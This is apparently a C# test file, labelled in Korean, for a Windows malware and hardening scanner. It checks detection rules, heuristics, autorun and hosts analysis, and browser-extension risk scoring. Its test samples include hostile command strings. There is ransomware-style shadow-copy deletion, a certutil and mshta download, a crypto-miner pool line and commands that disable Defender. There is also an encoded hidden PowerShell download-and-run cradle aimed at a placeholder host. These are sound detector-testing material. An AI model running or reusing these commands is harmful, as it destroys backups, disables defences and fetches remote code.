                Check("영어: 표에 없는 글은 그대로 둠", I18n.T("표에 없는 글") == "표에 없는 글", "");
                Check("영어: 문구 표가 채워져 있음", I18n.Count > 1000, I18n.Count + "개");
            }
            finally { I18n.English = was; }
            Check("한국어로 돌아오면 다시 한글", Labels.Of(Verdict.Danger) == "위험" || was, "");
            if (!was) Check("한국어 화면에서는 기록을 그대로 보여 줌", I18n.Show("실시간 감시: 주의 (점수 35)") == "실시간 감시: 주의 (점수 35)", "");
        }

        void TestAttack()
        {
            // 점검 설정 ID와 자동 실행 종류가 맞는 기법으로 연결되는지.
            List<AttackTechnique> a = new List<AttackTechnique>();
            Attack.ForHardening("wdigest", a);
            Check("WDigest는 자격 증명 탈취(T1003.001)", a.Count == 1 && a[0].Id == "T1003.001", a.Count == 0 ? "비어 있음" : a[0].Id);

            a = new List<AttackTechnique>();
            Attack.ForAutorun(AutorunKind.ScheduledTask, a);
            Check("예약 작업은 T1053.005", a.Count == 1 && a[0].Id == "T1053.005", a.Count == 0 ? "비어 있음" : a[0].Id);

            a = new List<AttackTechnique>();
            Attack.ForAutorun(AutorunKind.Service, a);
            Check("서비스는 T1543.003", a.Count == 1 && a[0].Id == "T1543.003", a.Count == 0 ? "비어 있음" : a[0].Id);

            // 깔끔히 맞는 기법이 없는 항목은 비워 둬야 함.
            a = new List<AttackTechnique>();
            Attack.ForHardening("wu", a);
            Check("애매한 항목(업데이트)은 비워 둠", a.Count == 0, "개수 " + a.Count);

            // 파일 근거 글에서 수법을 읽어냄.
            a = new List<AttackTechnique>();
            Attack.ForFileDetail("실행 파일에 디지털 서명 없음 / 키 입력 가로채기(API 조합)", a);
            Check("키 입력 가로채기는 T1056.001", a.Exists(delegate(AttackTechnique t) { return t.Id == "T1056.001"; }), "개수 " + a.Count);

            // 같은 기법을 두 번 넣어도 하나만.
            a = new List<AttackTechnique>();
            Attack.ForHardening("av", a);
            Attack.ForHardening("smartscreen", a);
            Check("같은 기법(T1562.001)은 중복 없이 하나", a.Count == 1, "개수 " + a.Count);

            // 표에 있는 기법은 URL을 올바로 만든다.
            AttackTechnique run = Attack.Get("T1547.001");
            Check("기법 URL 생성", run != null && run.Url == "https://attack.mitre.org/techniques/T1547/001/", run == null ? "없음" : run.Url);
        }


        void TestJson()
        {
            object o = MiniJson.Parse("{\"a\":{\"b\":[1,2.5,\"x\\n\\u00e9\",true,null]},\"한글\":\"값\"}");
            List<object> arr = MiniJson.AsList(MiniJson.Get(o, "a", "b"));
            Check("JSON: 중첩 객체·배열·이스케이프", arr != null && arr.Count == 5 && MiniJson.AsInt(arr[0]) == 1 && (double)arr[1] == 2.5 && (string)arr[2] == "x\n\u00e9" && MiniJson.AsBool(arr[3]) == true && arr[4] == null, null);
            Check("JSON: 한글 이름", MiniJson.AsString(MiniJson.Get(o, "한글")) == "값", null);
            Check("JSON: 깨진 입력은 null", MiniJson.TryParse("{\"a\":") == null && MiniJson.TryParse("[1,2") == null && MiniJson.TryParse("{} x") == null, null);
            Check("JSON: 없는 경로는 null", MiniJson.Get(o, "a", "zz", "y") == null, null);
        }

        void TestRules()
        {
            List<DetectRule> rules = AppConfig.BuiltInRules();
            int bad;
            AppConfig.ParseRules(AppConfig.ParseList(DefaultRules.Lines()), out bad);
            Check("기본 규칙을 모두 읽음", rules.Count >= 25 && bad == 0, "규칙 " + rules.Count + "개, 형식 오류 " + bad + "줄");
            DetectRule r = DetectRule.Parse("시험 | 40 | script,cmd | all | aaa||bbb ;; ccc<sp>ddd");
            Check("규칙 해석", r != null && r.Points == 40 && r.ForScript && r.ForCmd && !r.ForPe && r.Groups.Count == 2 && r.Groups[0].Length == 2 && r.Groups[1][0] == "ccc ddd", null);
            Check("규칙: 모든 묶음이 있어야 일치", r.Matches("x bbb y ccc ddd") && !r.Matches("x bbb y") && !r.Matches("ccc ddd"), null);
            DetectRule n = DetectRule.Parse("시험 | 10 | any | 2 | one ;; two ;; three");
            Check("규칙: N개 이상 일치", n != null && n.Matches("one three") && !n.Matches("two"), null);
            Check("규칙: 형식이 틀리면 버림", DetectRule.Parse("이름만") == null && DetectRule.Parse("a | 0 | any | all | x") == null && DetectRule.Parse("a | 10 | 없는대상 | all | xx") == null && DetectRule.Parse("a | 10 | any | 5 | xx ;; yy") == null, null);
            // 본문 한 번 훑기(빠른 방식)가 패턴을 하나씩 찾는 방식과 같은 결과를 내는지 견주어 봅니다.
            RuleMatcher m = RuleMatcher.For(rules);
            string[] samples = {
                "",
                "hello world, nothing to see here",
                J("cmd /c vssadmin.exe de", "lete sha", "dows /all /quiet & bcde", "dit /set {default} recoveryen", "abled no"),
                J("certutil -urlcache -f http://example.invalid/a.txt a.txt && mshta vbscript:close()"),
                J("xmr", "ig --donate", "-level 1 -o stra", "tum+ssl://pool.example.invalid:443 --co", "in monero"),
                J("Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\\Temp; netsh advfirewall set allprofiles state off"),
                J("var s = new ActiveXObject('WScript.Shell'); eval(String.fromCharCode(1,2)); x = new ActiveXObject('MSXML2.XMLHTTP'); s.Run('a')"),
                "powershell pwsh POWERSHELL reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v a /d b"
            };
            int same = 0, total = 0, matched = 0;
            foreach (string text in samples)
            {
                byte[] bytes = Encoding.ASCII.GetBytes(text);
                bool[] found = m.NewHits();
                m.Scan(bytes, bytes.Length, false, found);
                string lower = text.ToLowerInvariant();
                for (int i = 0; i < rules.Count; i++)
                {
                    bool fast = m.Matches(i, found), slow = rules[i].Matches(lower);
                    total++;
                    if (fast == slow) same++;
                    if (fast) matched++;
                }
            }
            Check("규칙: 한 번 훑기와 하나씩 찾기의 결과가 같음", same == total && matched >= 12, same + "/" + total + ", 일치한 규칙 " + matched + "건");
            byte[] wide = Encoding.Unicode.GetBytes(J("CERTUTIL  -UrlCache -f http://example.invalid"));
            bool[] w = m.NewHits();
            m.Scan(wide, wide.Length, false, w);
            int certRule = -1;
            for (int i = 0; i < rules.Count; i++) if (rules[i].Name.StartsWith("certutil")) certRule = i;
            Check("규칙: UTF-16·대문자 본문도 한 번 훑기로 찾음", certRule >= 0 && m.Matches(certRule, w), null);
            byte[] big = new byte[8 * 1024 * 1024];
            new Random(11).NextBytes(big);
            DateTime t0 = DateTime.UtcNow;
            m.Scan(big, big.Length, false, m.NewHits());
            double ms = (DateTime.UtcNow - t0).TotalMilliseconds;
            Check("규칙: 8MB 본문을 1초 안에 훑음", ms < 1000, ms.ToString("0") + "ms, 패턴 " + m.PatternCount + "개");
            Check("해시 줄 해석", AppConfig.HashOf(new string('a', 64) + "  메모") == new string('a', 64) && AppConfig.HashOf("abc") == null && AppConfig.HashOf(new string('g', 64)) == null, null);
        }

        void TestContent()
        {
            List<DetectRule> rules = AppConfig.BuiltInRules();
            byte[] zeros = new byte[4096];
            byte[] rnd = new byte[65536];
            new Random(7).NextBytes(rnd);
            Check("엔트로피: 같은 값만 있으면 0, 무작위는 8에 가까움", Heuristics.Entropy(zeros, 0, zeros.Length) == 0 && Heuristics.Entropy(rnd, 0, rnd.Length) > 7.9, Heuristics.Entropy(rnd, 0, rnd.Length).ToString("0.000"));

            string benign = "@echo off\r\necho hello\r\npause\r\n";
            byte[] b = Encoding.ASCII.GetBytes(benign);
            List<HeuristicHit> h = Heuristics.AnalyzeContent(@"C:\x\hello.cmd", b, b.Length, false, rules);
            Check("평범한 배치 파일은 신호 없음", h.Count == 0, Names(h));

            string cradle = J("$c = New-Object Net.Web", "Client\r\nI", "EX $c.Downl", "oadString('http://example.invalid/a')\r\n");
            b = Encoding.ASCII.GetBytes(cradle);
            h = Heuristics.AnalyzeContent(@"C:\x\a.ps1", b, b.Length, false, rules);
            Check("스크립트: 내려받아 실행", Sum(h) >= 40, Names(h));
            b = Encoding.Unicode.GetBytes(cradle);
            h = Heuristics.AnalyzeContent(@"C:\x\a.ps1", b, b.Length, false, rules);
            Check("스크립트: UTF-16으로 저장돼 있어도 탐지", Sum(h) >= 40, Names(h));
            h = Heuristics.AnalyzeContent(@"C:\x\a.txt", Encoding.ASCII.GetBytes(cradle), cradle.Length, false, rules);
            Check("스크립트용 규칙은 일반 글 파일에 적용하지 않음", h.Count == 0, Names(h));

            string enc = Convert.ToBase64String(Encoding.Unicode.GetBytes(cradle));
            string cmd = J("power", "shell.exe -nop -w hidden -e", "nc ", enc);
            h = Heuristics.AnalyzeCommandLine(cmd, rules);
            Check("명령줄: 인코딩한 PowerShell을 풀어서 탐지", Sum(h) >= 70, Names(h));
            Check("명령줄: 평범한 명령은 신호 없음", Heuristics.AnalyzeCommandLine("\"C:\\Program Files\\App\\app.exe\" --minimized", rules).Count == 0, null);
            Check("명령줄: -Encoding 옵션을 인코딩 명령으로 오해하지 않음", Heuristics.DecodeEncodedCommands("powershell Get-Content a.txt -Encoding UTF8AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA") == "", null);

            string shadow = J("vssadmin de", "lete sha", "dows /all /quiet");
            h = Heuristics.AnalyzeCommandLine("cmd.exe /c " + shadow, rules);
            Check("명령줄: 복구용 백업 삭제(랜섬웨어 수법)", Sum(h) >= 50, Names(h));
            string caret = J("vssa^dmin de^lete sha^dows /all");
            h = Heuristics.AnalyzeCommandLine("cmd /c " + caret, rules);
            Check("명령줄: ^ 로 끊어 쓴 난독화도 탐지", Sum(h) >= 50, Names(h));
            string pool = J("miner.exe -o stra", "tum+tcp://pool.example.invalid:3333 -u wallet");
            h = Heuristics.AnalyzeCommandLine(pool, rules);
            Check("명령줄: 채굴 풀 접속 주소", Sum(h) >= 45, Names(h));

            byte[] pe = FakePe();
            h = Heuristics.AnalyzeContent(@"C:\x\휴가사진.jpg", pe, pe.Length, false, rules);
            Check("그림 확장자인데 내용은 실행 파일", Sum(h) >= 40, Names(h));
            h = Heuristics.AnalyzeContent(@"C:\x\tool.exe", pe, pe.Length, false, rules);
            Check("실행 파일 확장자면 정상", h.Count == 0, Names(h));
            Check("실행 파일 머리 인식", PeInfo.Parse(pe, pe.Length).IsPe && !PeInfo.Parse(rnd, rnd.Length).IsPe && !PeInfo.Parse(new byte[10], 10).IsPe, null);

            h = Heuristics.AnalyzeName("C:\\x\\invoice\u202Efdp.exe");
            Check("이름: 글자 순서를 뒤집는 제어 문자", Sum(h) >= 40, Names(h));
            h = Heuristics.AnalyzeName(@"C:\x\문서.pdf                    .exe");
            Check("이름: 확장자 앞 긴 공백", Sum(h) >= 25, Names(h));

            using (MemoryStream ms = new MemoryStream())
            {
                using (ZipArchive z = new ZipArchive(ms, ZipArchiveMode.Create, true))
                {
                    using (Stream s = z.CreateEntry("견적서.pdf.js").Open()) s.WriteByte((byte)'/');
                    using (Stream s = z.CreateEntry("readme.txt").Open()) s.WriteByte((byte)'a');
                }
                ms.Position = 0;
                h = Heuristics.InspectZip(ms);
                Check("ZIP 안의 이중 확장자·스크립트", Sum(h) >= 50, Names(h));
            }
            using (MemoryStream ms = new MemoryStream(rnd)) Check("ZIP이 아닌 내용은 조용히 넘어감", Heuristics.InspectZip(ms).Count == 0, null);

            int zone; string src;
            Check("인터넷 표시 해석", ZoneInfo.Parse("[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://a.example/\r\nHostUrl=https://dl.example/setup.exe\r\n", out zone, out src) && zone == 3 && src == "https://dl.example/setup.exe", "zone " + zone + ", " + src);
            Check("인터넷 표시가 없으면 false", !ZoneInfo.Parse("", out zone, out src), null);

            // 이 프로그램 자신이 자기 규칙에 걸리지 않아야 합니다.
            string self = Application.ExecutablePath;
            if (File.Exists(self))
            {
                byte[] me = File.ReadAllBytes(self);
                PeInfo info = PeInfo.Parse(me, me.Length);
                Check("이 프로그램의 실행 파일 머리 해석", info.IsPe && info.IsDotNet && info.Sections.Count >= 2, "구역 " + info.Sections.Count + "개, .NET " + info.IsDotNet);
                h = Heuristics.AnalyzeContent(self, me, me.Length, false, rules);
                Check("이 프로그램 자신은 자기 규칙에 걸리지 않음", h.Count == 0, Names(h));
            }
            else Skip("이 프로그램 자신 검사", "실행 파일 경로를 알 수 없음");
        }

        void TestScoring2()
        {
            FileCheckResult r = Sample(SignatureStatus.Unsigned, true);
            r.Heuristics.Add(new HeuristicHit("시험 신호", 40, null));
            r.FromInternet = true;
            Scoring.Apply(r);
            Check("자체 분석 신호와 인터넷 표시가 점수에 반영", r.Score == 65 && r.Verdict == Verdict.Caution, "점수 " + r.Score);
            r = Sample(SignatureStatus.Valid, true);
            r.SignerTrusted = true;
            r.Signer = "Microsoft Windows";
            r.HashBlocked = true;
            Scoring.Apply(r);
            Check("차단 목록의 해시는 서명이 있어도 위험", r.Verdict == Verdict.Danger, "점수 " + r.Score);
            r = Sample(SignatureStatus.NotChecked, false);
            r.FromInternet = true;
            Scoring.Apply(r);
            Check("인터넷에서 받은 문서는 그것만으로 점수 없음", r.Score == 0, "점수 " + r.Score);
        }

        void TestAutorunLogic()
        {
            List<string> args = AutorunRules.SplitArgs("\"C:\\a b\\x.dll\",Start  /s   -k \"q w\"");
            Check("인수 나누기(따옴표 유지)", args.Count == 4 && args[0] == "C:\\a b\\x.dll,Start" && args[3] == "q w", string.Join("|", args.ToArray()));
            Dictionary<string, bool> fs = new Dictionary<string, bool>(StringComparer.OrdinalIgnoreCase);
            fs[@"C:\Windows\System32\powershell.exe"] = true;
            fs[@"C:\a b\x.dll"] = true;
            fs[@"C:\Tools\run.exe"] = true;
            Func<string, bool> exists = delegate(string p) { return fs.ContainsKey(p); };
            string[] dirs = { @"C:\Windows\System32", @"C:\Windows" };
            Check("실행 파일 이름을 전체 경로로", AutorunRules.ResolvePath("powershell", dirs, exists) == @"C:\Windows\System32\powershell.exe" && AutorunRules.ResolvePath(@"C:\Tools\run", dirs, exists) == @"C:\Tools\run.exe" && AutorunRules.ResolvePath("nothere.exe", dirs, exists) == "nothere.exe", null);
            Check("대신 실행해 주는 프로그램의 실제 대상 찾기", AutorunRules.FindPayload("\"C:\\a b\\x.dll\",Start /s", exists) == @"C:\a b\x.dll" && AutorunRules.FindPayload("/c echo hi", exists) == null, null);
            Check("대신 실행해 주는 프로그램 인식", AutorunRules.IsHostProgram(@"C:\Windows\System32\RunDll32.exe") && AutorunRules.IsHostProgram("wscript") && !AutorunRules.IsHostProgram(@"C:\x\app.exe"), null);

            byte[] off = AutorunRules.MakeApprovedValue(false, DateTime.UtcNow), on = AutorunRules.MakeApprovedValue(true, DateTime.UtcNow);
            Check("시작 항목 켜기·끄기 값", off.Length == 12 && on.Length == 12 && AutorunRules.IsDisabledValue(off) && !AutorunRules.IsDisabledValue(on) && !AutorunRules.IsDisabledValue(null)
                && AutorunRules.IsDisabledValue(new byte[] { 7, 0, 0, 0 }) && !AutorunRules.IsDisabledValue(new byte[] { 6, 0, 0, 0 }), null);

            string xml = "\uFEFF<?xml version=\"1.0\" encoding=\"UTF-16\"?><Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">"
                + "<RegistrationInfo><Author>EXAMPLE\\user</Author></RegistrationInfo><Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger><BootTrigger/></Triggers>"
                + "<Principals><Principal id=\"Author\"><RunLevel>HighestAvailable</RunLevel></Principal></Principals><Settings><Enabled>false</Enabled><Hidden>true</Hidden></Settings>"
                + "<Actions Context=\"Author\"><Exec><Command>C:\\Tools\\run.exe</Command><Arguments>/silent &amp; more</Arguments></Exec><Exec><Command>second.exe</Command></Exec></Actions></Task>";
            TaskInfo t = AutorunRules.ParseTaskXml(xml);
            Check("예약 작업 정의 해석", t != null && t.Actions.Count == 2 && t.Actions[0].Command == @"C:\Tools\run.exe" && t.Actions[0].Arguments == "/silent & more" && t.Author == "EXAMPLE\\user" && !t.Enabled && t.Hidden && t.HighestPrivileges && t.Triggers == "로그온할 때, 부팅할 때",
                t == null ? "해석 실패" : t.Actions.Count + "개 동작, 실행 시점 " + t.Triggers);
            Check("깨진 작업 정의는 null", AutorunRules.ParseTaskXml("<Task><Actions>") == null && AutorunRules.ParseTaskXml("") == null, null);

            List<DetectRule> rules = AppConfig.BuiltInRules();
            AutorunEntry e = new AutorunEntry();
            e.Kind = AutorunKind.RunKey; e.Location = "HKCU"; e.Name = "Updater";
            e.Command = J("power", "shell -w hidden -ep bypass -c \"I", "EX (New-Object Net.Web", "Client).Downl", "oadString('http://example.invalid/x')\"");
            AutorunRules.Evaluate(e, rules);
            Check("자동 실행: 내려받아 실행하는 명령은 주의 이상", e.Verdict != Verdict.Safe && e.Score >= 55, "점수 " + e.Score + " — " + string.Join(" / ", e.Reasons.ToArray()));
            AutorunEntry ok = new AutorunEntry();
            ok.Kind = AutorunKind.RunKey; ok.Location = "HKCU"; ok.Name = "App"; ok.Command = "\"C:\\Program Files\\App\\app.exe\" --tray";
            FileCheckResult f = Sample(SignatureStatus.Valid, true);
            f.Signer = "Example Corp";
            Scoring.Apply(f);
            ok.File = f;
            AutorunRules.Evaluate(ok, rules);
            Check("자동 실행: 서명된 평범한 프로그램은 안전", ok.Verdict == Verdict.Safe, "점수 " + ok.Score);
            AutorunEntry hook = new AutorunEntry();
            hook.Kind = AutorunKind.SystemHook; hook.Location = "IFEO"; hook.Name = "Debugger"; hook.Command = "cmd.exe";
            hook.Hits.Add(new HeuristicHit("접근성 도구 바꿔치기", 70, null));
            AutorunRules.Evaluate(hook, rules);
            Check("자동 실행: 로그온 화면 뒷문은 위험", hook.Verdict == Verdict.Danger, "점수 " + hook.Score);

            string dir = NewTempDir();
            try
            {
                string file = Path.Combine(dir, "baseline.txt");
                Check("기준 목록이 없으면 null", AutorunRules.LoadBaseline(file) == null, null);
                List<AutorunEntry> list = new List<AutorunEntry>();
                list.Add(ok);
                AutorunRules.SaveBaseline(file, list);
                list.Add(e);
                int fresh = AutorunRules.MarkNew(list, AutorunRules.LoadBaseline(file));
                Check("기준 목록 이후 새로 생긴 항목만 표시", fresh == 1 && e.IsNew && !ok.IsNew, "새 항목 " + fresh);
            }
            finally { try { Remedy.DeleteFolder(dir); } catch { } }
        }

        void TestHosts()
        {
            string text = "# 주석\r\n127.0.0.1 localhost\r\n::1 localhost\r\n0.0.0.0 ads.example.com tracker.example.net\r\n"
                + "0.0.0.0 update.ahnlab.com\r\n203.0.113.9 www.naver.com # 가짜\r\n192.168.0.10 nas.home\r\n198.51.100.7 intranet.example.org\r\n";
            List<HostsEntry> es = HostsAnalyzer.Analyze(text);
            Dictionary<string, HostsEntry> by = new Dictionary<string, HostsEntry>();
            foreach (HostsEntry e in es) by[e.Host] = e;
            Check("hosts: 항목 수", es.Count == 8, es.Count + "개");
            Check("hosts: localhost와 광고 차단 항목은 정상", by["localhost"].Status == CheckStatus.Good && by["ads.example.com"].Status == CheckStatus.Good, null);
            Check("hosts: 백신 업데이트 차단은 취약", by["update.ahnlab.com"].Status == CheckStatus.Bad, by["update.ahnlab.com"].Why);
            Check("hosts: 주요 사이트를 다른 주소로 돌리면 취약", by["www.naver.com"].Status == CheckStatus.Bad, by["www.naver.com"].Why);
            Check("hosts: 내부 주소는 참고, 외부 주소는 주의", by["nas.home"].Status == CheckStatus.Info && by["intranet.example.org"].Status == CheckStatus.Caution, null);
            HardeningItem item = HardeningRules.Hosts(es, null);
            Check("hosts 종합 판정", item.Status == CheckStatus.Bad && HardeningRules.Hosts(HostsAnalyzer.Analyze("127.0.0.1 localhost"), null).Status == CheckStatus.Good && HardeningRules.Hosts(null, "IOException").Status == CheckStatus.Unknown, item.Detail);
        }

        void TestHardeningLogic()
        {
            DateTime today = new DateTime(2026, 12, 7);
            List<AvProductInfo> avs = new List<AvProductInfo>();
            AvProductInfo v3 = new AvProductInfo(); v3.Name = "백신A"; v3.RealTimeOn = true; v3.UpToDate = true; avs.Add(v3);
            AvProductInfo def = new AvProductInfo(); def.Name = "백신B"; def.RealTimeOn = false; def.UpToDate = true; avs.Add(def);
            Check("백신: 하나라도 켜져 있으면 양호", HardeningRules.Antivirus(avs, null).Status == CheckStatus.Good, null);
            v3.RealTimeOn = false;
            Check("백신: 모두 꺼져 있으면 취약, 조회 실패는 확인 불가", HardeningRules.Antivirus(avs, null).Status == CheckStatus.Bad && HardeningRules.Antivirus(avs, "ManagementException").Status == CheckStatus.Unknown, null);
            Check("방화벽", HardeningRules.Firewall(1, 1, 1, false).Status == CheckStatus.Good && HardeningRules.Firewall(1, 1, 0, false).Status == CheckStatus.Bad
                && HardeningRules.Firewall(1, 0, 1, false).Status == CheckStatus.Caution && HardeningRules.Firewall(1, 1, 0, true).Status == CheckStatus.Good && HardeningRules.Firewall(null, null, null, false).Status == CheckStatus.Unknown, null);
            Check("UAC", HardeningRules.Uac(1, 5).Status == CheckStatus.Good && HardeningRules.Uac(0, 5).Status == CheckStatus.Bad && HardeningRules.Uac(1, 0).Status == CheckStatus.Caution && HardeningRules.Uac(null, null).Status == CheckStatus.Unknown, null);
            Check("Windows 업데이트 날짜", HardeningRules.Updates(today.AddDays(-10), today, false, false).Status == CheckStatus.Good && HardeningRules.Updates(today.AddDays(-60), today, false, false).Status == CheckStatus.Caution
                && HardeningRules.Updates(today.AddDays(-120), today, false, false).Status == CheckStatus.Bad && HardeningRules.Updates(null, today, false, false).Status == CheckStatus.Unknown
                && HardeningRules.Updates(today.AddDays(-3), today, false, true).Status == CheckStatus.Info, null);
            Check("Windows 버전 지원 상태", HardeningRules.OsSupport(26200, today).Status == CheckStatus.Good && HardeningRules.OsSupport(26100, today).Status == CheckStatus.Caution
                && HardeningRules.OsSupport(19045, today).Status == CheckStatus.Caution && HardeningRules.OsSupport(26300, today).Status == CheckStatus.Unknown && HardeningRules.OsSupport(7601, today).Status == CheckStatus.Bad,
                HardeningRules.OsSupport(26100, today).Detail);
            Check("SMBv1", HardeningRules.Smb1(null, null).Status == CheckStatus.Good && HardeningRules.Smb1(1, null).Status == CheckStatus.Bad && HardeningRules.Smb1(0, 2).Status == CheckStatus.Bad && HardeningRules.Smb1(0, 4).Status == CheckStatus.Good, null);
            Check("원격 데스크톱", HardeningRules.RemoteDesktop(1, 1).Status == CheckStatus.Good && HardeningRules.RemoteDesktop(0, 1).Status == CheckStatus.Caution && HardeningRules.RemoteDesktop(0, 0).Status == CheckStatus.Bad, null);
            List<string> nopw = new List<string>();
            Check("계정", HardeningRules.Accounts(false, nopw, null).Status == CheckStatus.Good && HardeningRules.Accounts(true, nopw, null).Status == CheckStatus.Bad && HardeningRules.Accounts(null, nopw, "오류").Status == CheckStatus.Unknown, null);
            Check("SmartScreen", HardeningRules.SmartScreen(null, null).Status == CheckStatus.Good && HardeningRules.SmartScreen("Off", null).Status == CheckStatus.Bad && HardeningRules.SmartScreen("Warn", 0).Status == CheckStatus.Bad, null);
            Check("프록시", HardeningRules.Proxy(0, "", null).Status == CheckStatus.Good && HardeningRules.Proxy(1, "203.0.113.5:8080", null).Status == CheckStatus.Caution && HardeningRules.Proxy(0, null, "http://x.example/p.pac").Status == CheckStatus.Caution, null);
            Check("열린 포트", HardeningRules.ListeningPorts(new int[] { 135, 445, 49664 }, null).Status == CheckStatus.Good && HardeningRules.ListeningPorts(new int[] { 445, 3389, 5900 }, null).Status == CheckStatus.Caution && HardeningRules.ListeningPorts(null, "오류").Status == CheckStatus.Unknown, null);
            Check("암호 평문 보관·보안 부팅·드라이브 암호화", HardeningRules.WDigest(1).Status == CheckStatus.Bad && HardeningRules.WDigest(null).Status == CheckStatus.Good && HardeningRules.SecureBoot(1).Status == CheckStatus.Good
                && HardeningRules.SecureBoot(0).Status == CheckStatus.Caution && HardeningRules.SecureBoot(null).Status == CheckStatus.Unknown && HardeningRules.BitLocker(1, null).Status == CheckStatus.Good && HardeningRules.BitLocker(2, null).Status == CheckStatus.Info && HardeningRules.BitLocker(null, "x").Status == CheckStatus.Unknown, null);
            Check("지원이 끝난 프로그램", HardeningRules.EndOfLifePrograms(new string[] { "Google Chrome", "Adobe Flash Player 32 NPAPI" }).Status == CheckStatus.Caution && HardeningRules.EndOfLifePrograms(new string[] { "Google Chrome" }).Status == CheckStatus.Good, null);
            DateTime? d1 = Hardening.ParseHotfixDate("11/12/2026"), d2 = Hardening.ParseHotfixDate("20261112"), d3 = Hardening.ParseHotfixDate("garbage");
            Check("업데이트 설치 날짜 형식", d1.HasValue && d1.Value == new DateTime(2026, 11, 12) && d2.HasValue && d2.Value == d1.Value && !d3.HasValue, null);
        }

        static BrowserExtension Ext(int location, bool? store, string update, params string[] perms)
        {
            BrowserExtension x = new BrowserExtension();
            x.Browser = "Chrome"; x.Profile = "Default"; x.Id = "id"; x.Name = "시험"; x.Location = location; x.FromStore = store; x.UpdateUrl = update; x.Enabled = true;
            x.Permissions.AddRange(perms);
            return x;
        }

        void TestExtensionLogic()
        {
            const string store = "https://clients2.google.com/service/update2/crx";
            BrowserExtension x = Ext(1, true, store, "<all_urls>", "webRequest", "cookies");
            ExtensionRisk.Evaluate(x, false);
            Check("확장: 스토어 확장은 권한이 넓어도 안전(권한 수준만 높음)", x.Verdict == Verdict.Safe && x.PermissionLevel == "높음" && x.AllSites, "점수 " + x.Score);
            x = Ext(4, false, "", "<all_urls>");
            ExtensionRisk.Evaluate(x, false);
            Check("확장: 직접 불러온 확장 + 모든 사이트 권한은 주의", x.Verdict == Verdict.Caution && x.Score == 55, "점수 " + x.Score);
            x = Ext(9, false, "http://203.0.113.9/update.xml", "*://*/*", "nativeMessaging");
            ExtensionRisk.Evaluate(x, false);
            Check("확장: 정책 강제 설치 + 외부 업데이트 + 넓은 권한은 위험", x.Verdict == Verdict.Danger, "점수 " + x.Score);
            x = Ext(9, false, store, "*://*/*");
            ExtensionRisk.Evaluate(x, true);
            Check("확장: 회사 관리 PC의 정책 설치는 정상", x.Verdict == Verdict.Safe, "점수 " + x.Score);
            x = Ext(6, true, store, "storage");
            ExtensionRisk.Evaluate(x, false);
            BrowserExtension side = Ext(3, false, "http://203.0.113.9/u.xml", "tabs");
            ExtensionRisk.Evaluate(side, false);
            Check("확장: 기본 구성으로 스토어에서 설치된 확장은 안전, 스토어를 거치지 않은 외부 설치는 주의", x.Verdict == Verdict.Safe && x.Score == 0 && side.Verdict == Verdict.Caution, "점수 " + x.Score + " / " + side.Score);
            x = Ext(4, false, "", "<all_urls>");
            x.Enabled = false;
            ExtensionRisk.Evaluate(x, false);
            Check("확장: 꺼져 있으면 점수 절반", x.Score == 27, "점수 " + x.Score);
            Check("스토어 주소 판별", ExtensionRisk.IsStoreUrl(store) && ExtensionRisk.IsStoreUrl("https://edge.microsoft.com/extensionwebstorebase/v1/crx") && !ExtensionRisk.IsStoreUrl("https://google.com.evil.example/x") && !ExtensionRisk.IsStoreUrl(""), null);
            Check("브라우저 바로 가기 인수 판단", Browsers.JudgeShortcutArgs("") == null && Browsers.JudgeShortcutArgs("--profile-directory=\"Profile 1\"") == null && Browsers.JudgeShortcutArgs("--app=https://mail.example.com/") == null
                && Browsers.JudgeShortcutArgs("http://ads.example.com/") != null && Browsers.JudgeShortcutArgs("--load-extension=C:\\x") != null, null);
        }

        void TestBrowserFixture()
        {
            string root = NewTempDir();
            try
            {
                string profile = Path.Combine(root, "Default");
                string extRoot = Path.Combine(profile, "Extensions");
                string ext = Path.Combine(Path.Combine(extRoot, "aaaabbbbccccddddeeeeffffgggghhhh"), "1.2.3_0");
                Directory.CreateDirectory(Path.Combine(Path.Combine(ext, "_locales"), "en"));
                File.WriteAllText(Path.Combine(ext, "manifest.json"), "{\"manifest_version\":3,\"name\":\"__MSG_appName__\",\"version\":\"1.2.3\",\"default_locale\":\"en\",\"update_url\":\"https://clients2.google.com/service/update2/crx\",\"permissions\":[\"storage\",\"tabs\"],\"host_permissions\":[\"<all_urls>\"]}", new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(Path.Combine(Path.Combine(ext, "_locales"), "en"), "messages.json"), "{\"appname\":{\"message\":\"Sample Blocker\"}}", new UTF8Encoding(false));
                string unpacked = Path.Combine(root, "dev-ext");
                Directory.CreateDirectory(unpacked);
                File.WriteAllText(Path.Combine(unpacked, "manifest.json"), "{\"name\":\"Dev Thing\",\"version\":\"0.1\",\"content_scripts\":[{\"matches\":[\"*://*/*\"],\"js\":[\"a.js\"]}]}", new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(profile, "Preferences"),
                    "{\"safebrowsing\":{\"enabled\":false},\"session\":{\"restore_on_startup\":4,\"startup_urls\":[\"http://start.example.com/\"]},"
                    + "\"profile\":{\"content_settings\":{\"exceptions\":{\"notifications\":{\"https://news.example.com:443,*\":{\"setting\":1},\"https://blocked.example.com:443,*\":{\"setting\":2}}}}}}", new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(profile, "Secure Preferences"),
                    "{\"extensions\":{\"settings\":{"
                    + "\"aaaabbbbccccddddeeeeffffgggghhhh\":{\"location\":1,\"from_webstore\":true,\"state\":1,\"path\":\"aaaabbbbccccddddeeeeffffgggghhhh\\\\1.2.3_0\"},"
                    + "\"ddddeeeeffffgggghhhhaaaabbbbcccc\":{\"location\":4,\"from_webstore\":false,\"disable_reasons\":[],\"path\":" + JsonString(unpacked) + "},"
                    + "\"componentcomponentcomponentcompo\":{\"location\":5,\"path\":\"x\",\"manifest\":{\"name\":\"Builtin\",\"version\":\"1\"}}}}}", new UTF8Encoding(false));

                BrowserAudit a = new BrowserAudit();
                Browsers.ScanChromiumRoot("Chrome", root, a, false);
                BrowserExtension store = null, dev = null;
                foreach (BrowserExtension x in a.Extensions) { if (x.Id.StartsWith("aaaa")) store = x; if (x.Id.StartsWith("dddd")) dev = x; }
